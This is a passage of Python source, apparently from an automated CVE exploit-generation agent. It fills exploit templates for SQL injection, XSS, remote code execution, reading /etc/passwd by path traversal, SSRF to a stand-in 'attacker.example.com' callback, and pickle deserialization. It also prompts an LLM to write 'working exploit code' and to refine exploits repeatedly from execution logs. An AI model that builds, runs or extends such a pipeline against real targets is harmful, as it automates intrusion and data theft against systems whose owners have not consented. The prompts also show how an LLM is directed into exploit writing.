Generate the COMPLETE refined exploit code. Return ONLY the code, no explanations."""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "exploit_code": exploit_code[:3000],
                "success": success,
                "exit_code": exit_code,
                "logs": logs[-1000:] if logs else "No output",
                "history": history_context,
            })

            content = result.content if hasattr(result, 'content') else str(result)

            self.logger.info(
                "structured_refinement_completed",
                cve_id=cve_id,
            )

            return {
                "code": content,
                "language": "python",
                "notes": f"Refined using structured feedback",
                "refinement_type": "structured_feedback",
            }
        except Exception as e:
            self.logger.error("structured_refinement_failed", error=str(e), cve_id=cve_id)
            # Return original code on error
            return {
                "code": exploit_code,
                "notes": f"Refinement failed: {e}",
            }

    def cleanup_workflow_state(self, workflow_id: str) -> None:
        """
        Clean up workflow-specific state after workflow completion.

        Removes technique trackers and session summaries for the completed
        workflow to free memory.  Called by the orchestrator when a workflow
        reaches a terminal state (completed, failed, or cancelled).
        """
        if workflow_id in self.workflow_technique_trackers:
            del self.workflow_technique_trackers[workflow_id]
        if workflow_id in self.workflow_session_summaries:
            del self.workflow_session_summaries[workflow_id]
        self.logger.info("cleaned_workflow_state", workflow_id=workflow_id)

    def _generate_sqli_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate SQL injection exploit from template."""
        # Extract info from analysis
        description = analysis.get("exploit_strategy", "SQL Injection")

        # Common SQLi payloads
        payload = "' OR '1'='1"
        param = "id"  # Common parameter
        success_check = "'admin' in response.text or 'root' in response.text"

        code = ExploitTemplate.SQL_INJECTION.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            payload=payload,
            param=param,
            success_check=success_check,
        )

        return {
            "code": code,
            "language": "python",
            "type": "sql_injection",
            "usage": f"python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify TARGET_URL and VULNERABLE_PARAM as needed",
        }

    def _generate_xss_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate XSS exploit from template."""
        payload = "<script>alert('XSS')</script>"
        param = "comment"

        code = ExploitTemplate.XSS.format(
            cve_id=cve_id,
            target_url=target_url,
            payload=payload,
            param=param,
        )

        return {
            "code": code,
            "language": "html",
            "type": "xss",
            "usage": "Open exploit.html in browser",
            "dependencies": [],
            "notes": "Configure target URL in the HTML file",
        }

    def _generate_rce_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate RCE exploit from template."""
        description = analysis.get("exploit_strategy", "Remote Code Execution")
        command = "id"  # Safe test command
        param = "cmd"

        code = ExploitTemplate.RCE.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            command=command,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "rce",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify COMMAND to execute different commands",
        }

    def _generate_directory_traversal_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate directory traversal exploit from template."""
        description = analysis.get("exploit_strategy", "Directory Traversal")
        target_file = "etc/passwd"  # Common target
        param = "file"  # Common parameter name

        code = ExploitTemplate.DIRECTORY_TRAVERSAL.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            target_file=target_file,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "directory_traversal",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify TARGET_FILE to read different files",
        }

    def _generate_ssrf_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate SSRF exploit from template."""
        description = analysis.get("exploit_strategy", "Server-Side Request Forgery")
        callback_url = "http://attacker.example.com/callback"  # Placeholder
        param = "url"  # Common parameter name

        code = ExploitTemplate.SSRF.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            callback_url=callback_url,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "ssrf",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify CALLBACK_URL for external verification",
        }

    def _generate_deserialization_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate deserialization exploit from template."""
        description = analysis.get("exploit_strategy", "Unsafe Deserialization")
        param = "data"  # Common parameter name

        code = ExploitTemplate.DESERIALIZATION.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "deserialization",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Payload uses pickle serialization - modify for other formats",
        }

    async def _generate_with_llm(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate exploit using LLM for complex vulnerabilities."""
        if not self.llm_client:
            raise GenerationException("LLM not available for complex exploit generation")

        from langchain_core.prompts import ChatPromptTemplate

        prompt = ChatPromptTemplate.from_messages([
            ("system", """You are an expert exploit developer creating proof-of-concept exploits.
Generate working exploit code that is:
- Well-documented
- Uses ethical hacking practices
- Includes error handling
- Has clear usage instructions"""),
            ("user", """Create a proof-of-concept exploit for:

CVE ID: {cve_id}
Vulnerability Type: {vuln_type}
Attack Strategy: {strategy}
Attack Vectors: {vectors}
Target URL: {target_url}

Generate complete exploit code with:
1. Proper imports and setup
2. Clear documentation
3. Error handling
4. Usage instructions

Provide the exploit in the language best suited for this vulnerability (Python, JavaScript, Bash, etc.).
"""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "cve_id": cve_id,
                "vuln_type": analysis.get("vulnerability_type", "unknown"),
                "strategy": analysis.get("exploit_strategy", ""),
                "vectors": str(analysis.get("attack_vectors", [])),
                "target_url": target_url,
            })

            content = result.content if hasattr(result, 'content') else str(result)

            return {
                "code": content,
                "language": "python",  # Default
                "type": analysis.get("vulnerability_type", "unknown"),
                "usage": "See code comments",
                "dependencies": [],
                "notes": "LLM-generated exploit - review before use",
            }

        except Exception as e:
            self.logger.error("llm_generation_failed", error=str(e))
            raise GenerationException(f"Failed to generate exploit with LLM: {e}")

    async def _refine_with_llm(
        self,
        cve_id: str,
        exploit_code: str,
        feedback: dict,
    ) -> dict:
        """Refine exploit based on validation feedback."""
        if not self.llm_client:
            # Return original if no LLM
            return {
                "code": exploit_code,
                "notes": "Refinement requires LLM (not available)",
            }

        from langchain_core.prompts import ChatPromptTemplate

        prompt = ChatPromptTemplate.from_messages([
            ("system", """You are an exploit developer refining exploit code based on testing feedback."""),
            ("user", """Refine this exploit code:

```
{exploit_code}
```

Validation Feedback:
{feedback}

Improve the exploit to address the feedback. Return the complete refined exploit code."""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "exploit_code": exploit_code[:4000],
                "feedback": str(feedback),
            })

            content = result.content if hasattr(result, 'content') else str(result)

            return {
                "code": content,
                "language": "python",
                "notes": "Refined based on validation feedback",
            }

        except Exception as e:
            self.logger.error("refinement_llm_failed", error=str(e))
            return {
                "code": exploit_code,
                "notes": f"Refinement failed: {e}",
            }
